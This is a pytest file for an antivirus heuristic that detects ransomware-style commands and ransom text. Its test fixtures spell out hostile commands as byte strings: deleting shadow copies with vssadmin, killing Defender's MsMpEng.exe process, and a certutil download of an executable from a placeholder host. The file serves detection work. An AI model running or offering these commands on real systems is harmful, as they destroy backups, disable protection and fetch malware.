"""内嵌攻击命令 / 勒索文本启发式回归。"""
from __future__ import annotations

from dreamav.scan.artifacts import CATEGORY_COUNT, analyze


def test_two_categories_escalate() -> None:
    blob = (
        b"cmd /c vssadmin delete shadows /all /quiet && "
        b"taskkill /f /im MsMpEng.exe"
    )
    hit = analyze(blob)
    assert hit.hit is True
    assert set(hit.categories) >= {"shadow_delete", "av_disable"}
    assert hit.escalate is True
    assert "vssadmin" in hit.evidence["shadow_delete"][0].lower()


def test_single_category_does_not_escalate() -> None:
    blob = b"Your files have been encrypted. Readme_for_decrypt.txt"
    hit = analyze(blob)
    assert hit.categories == ["ransom_note"]
    assert hit.escalate is False


def test_clean_text_has_no_hit() -> None:
    hit = analyze(b"hello world, this is a normal document about quarterly results")
    assert hit.hit is False
    assert hit.escalate is False
    assert CATEGORY_COUNT >= 6


def test_large_file_scans_head_and_tail() -> None:
    # 尾部（overlay）里的命令也要命中：只扫头部会漏掉后置配置
    padding = b"A" * (9 * 1024 * 1024)
    blob = b"MZ" + padding + b"certutil -urlcache -f http://x/a.exe a.exe"
    hit = analyze(blob)
    assert "download_exec" in hit.categories
    assert hit.scanned_bytes <= 8 * 1024 * 1024


def test_anti_vm_category() -> None:
    blob = b"if (vmware || virtualbox) { SbieDll.dll }"
    hit = analyze(blob)
    assert "anti_vm" in hit.categories
    assert hit.escalate is False  # 单类不升级
    both = analyze(blob + b"vssadmin delete shadows /all")
    assert "anti_vm" in both.categories and "shadow_delete" in both.categories
    assert both.escalate is True
